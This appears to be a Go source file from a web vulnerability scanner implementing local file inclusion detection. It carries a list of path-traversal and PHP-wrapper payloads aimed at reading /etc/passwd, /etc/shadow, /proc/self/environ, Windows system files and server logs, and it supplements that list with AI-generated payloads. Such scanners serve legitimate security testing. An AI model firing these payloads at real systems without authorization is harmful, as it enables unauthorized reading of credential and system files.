package webvuln

import (
	"context"
	"strings"
	"sync"

	"the_almighty/internal/ai"
	"the_almighty/internal/httpengine"
	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

type lfiScanner struct{}

func NewLFIScanner() Scanner       { return &lfiScanner{} }
func (s *lfiScanner) Name() string { return "lfi" }

// ── Payloads ──────────────────────────────────────────────────────────────────

// lfiPayloads covers directory traversal across OS types, encodings and wrappers.
var lfiPayloads = []struct {
	payload     string
	fingerprint string // expected content in successful response
	note        string
}{
	// Unix — basic traversal
	{"../../../../../../../../etc/passwd", "root:x:0:0:", "unix-traversal"},
	{"../../../../../../../etc/passwd", "root:x:0:0:", "unix-traversal"},
	{"../../etc/passwd", "root:x:0:0:", "unix-traversal"},
	// URL-encoded
	{"..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd", "root:x:0:0:", "url-encoded"},
	{"%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "root:x:0:0:", "double-url-encoded"},
	// Double-encoded
	{"..%252F..%252F..%252F..%252Fetc%252Fpasswd", "root:x:0:0:", "double-url-encoded"},
	// Null byte (PHP <= 5.3)
	{"../../../../etc/passwd%00", "root:x:0:0:", "null-byte"},
	{"../../../../etc/passwd\x00", "root:x:0:0:", "null-byte-raw"},
	// PHP wrappers
	{"php://filter/convert.base64-encode/resource=../../../../etc/passwd", "cm9vdDp4OjA6MDo", "php-wrapper-base64"},
	{"php://filter/read=string.rot13/resource=index.php", "<?cuc", "php-wrapper-rot13"},
	{"php://filter/convert.base64-encode/resource=index.php", "", "php-wrapper-index"},
	{"php://input", "", "php-input"},
	// /proc targets
	{"/proc/self/environ", "HTTP_", "/proc/environ"},
	{"/proc/self/cmdline", "", "/proc/cmdline"},
	{"/proc/version", "Linux version", "/proc/version"},
	// Windows
	{"C:\\Windows\\win.ini", "[extensions]", "win-path"},
	{"C:\\Windows\\System32\\drivers\\etc\\hosts", "localhost", "win-hosts"},
	{"..\\..\\..\\..\\..\\..\\Windows\\win.ini", "[extensions]", "win-traversal"},
	{"..%5C..%5C..%5C..%5CWindows%5Cwin.ini", "[extensions]", "win-url-encoded"},
	// Interesting unix files
	{"../../../../etc/hosts", "localhost", "unix-hosts"},
	{"../../../../etc/shadow", "root:", "unix-shadow"},
	{"../../../../etc/group", "root:x:0:", "unix-group"},
	{"../../../../var/log/apache2/access.log", "GET /", "apache-log"},
	{"../../../../var/log/nginx/access.log", "GET /", "nginx-log"},
}

func (s *lfiScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	var findings []types.Finding
	var mu sync.Mutex

	scanInjectable(ctx, endpoints, func(ctx context.Context, endpoint string, pt injPoint) {
		payloads := append([]struct {
			payload     string
			fingerprint string
			note        string
		}{}, lfiPayloads...)
		if ai.PayloadAvailable() && paramMatchesClass(pt.Name, "lfi") {
			if base, err := sendInjected(ctx, endpoint, pt, "test"); err == nil && base != nil {
				tech, waf, _ := respTech(base)
				for _, line := range aiPayloads(ctx, ai.PayloadContext{
					VulnClass:  "lfi",
					Surface:    pt.Surface,
					Param:      pt.Name,
					URL:        endpoint,
					Reflection: "local file inclusion / path traversal; read-only detection",
					Tech:       tech,
					WAF:        waf,
					Extra:      semanticExtra(pt.Name),
				}, 8) {
					payloads = append(payloads, struct {
						payload     string
						fingerprint string
						note        string
					}{line, "root:x:0:0:", "ai-generated"})
				}
			}
		}
		for _, p := range payloads {
			resp, err := sendInjected(ctx, endpoint, pt, p.payload)
			if err != nil || resp == nil {
				continue
			}
			if hit, evidence := checkLFIResp(resp, p.payload, p.fingerprint); hit {
				mu.Lock()
				findings = append(findings, types.Finding{
					Type:  "lfi",
					Value: endpoint,
					Meta: map[string]any{
						"parameter": pt.Name,
						"surface":   pt.Surface,
						"payload":   p.payload,
						"note":      p.note,
						"evidence":  truncate(evidence, 100),
					},
				})
				mu.Unlock()
				logger.Info("webvuln: LFI found at %s %s=%s [%s]", endpoint, pt.Surface, pt.Name, p.note)
				return
			}
		}
	})
	return findings
}

func checkLFIResp(resp *httpengine.Response, payload, fingerprint string) (bool, string) {
	bodyStr := string(resp.Body)

	// PHP base64 wrapper — check for valid base64 blob (>100 chars, mostly alnum)
	if strings.Contains(payload, "base64-encode") {
		if len(bodyStr) > 100 && isBase64Like(bodyStr) {
			return true, bodyStr[:min64(len(bodyStr), 80)]
		}
	}

	if fingerprint == "" {
		return false, ""
	}
	if strings.Contains(bodyStr, fingerprint) {
		// Find a 100-char window around the fingerprint
		idx := strings.Index(bodyStr, fingerprint)
		start := idx - 20
		if start < 0 {
			start = 0
		}
		end := idx + len(fingerprint) + 60
		if end > len(bodyStr) {
			end = len(bodyStr)
		}
		return true, bodyStr[start:end]
	}
	return false, ""
}

func isBase64Like(s string) bool {
	s = strings.TrimSpace(s)
	alphanum := 0
	for _, c := range s {
		if (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
			(c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=' {
			alphanum++
		}
	}
	return len(s) > 0 && float64(alphanum)/float64(len(s)) > 0.85
}

func min64(a, b int) int {
	if a < b {
		return a
	}
	return b
}
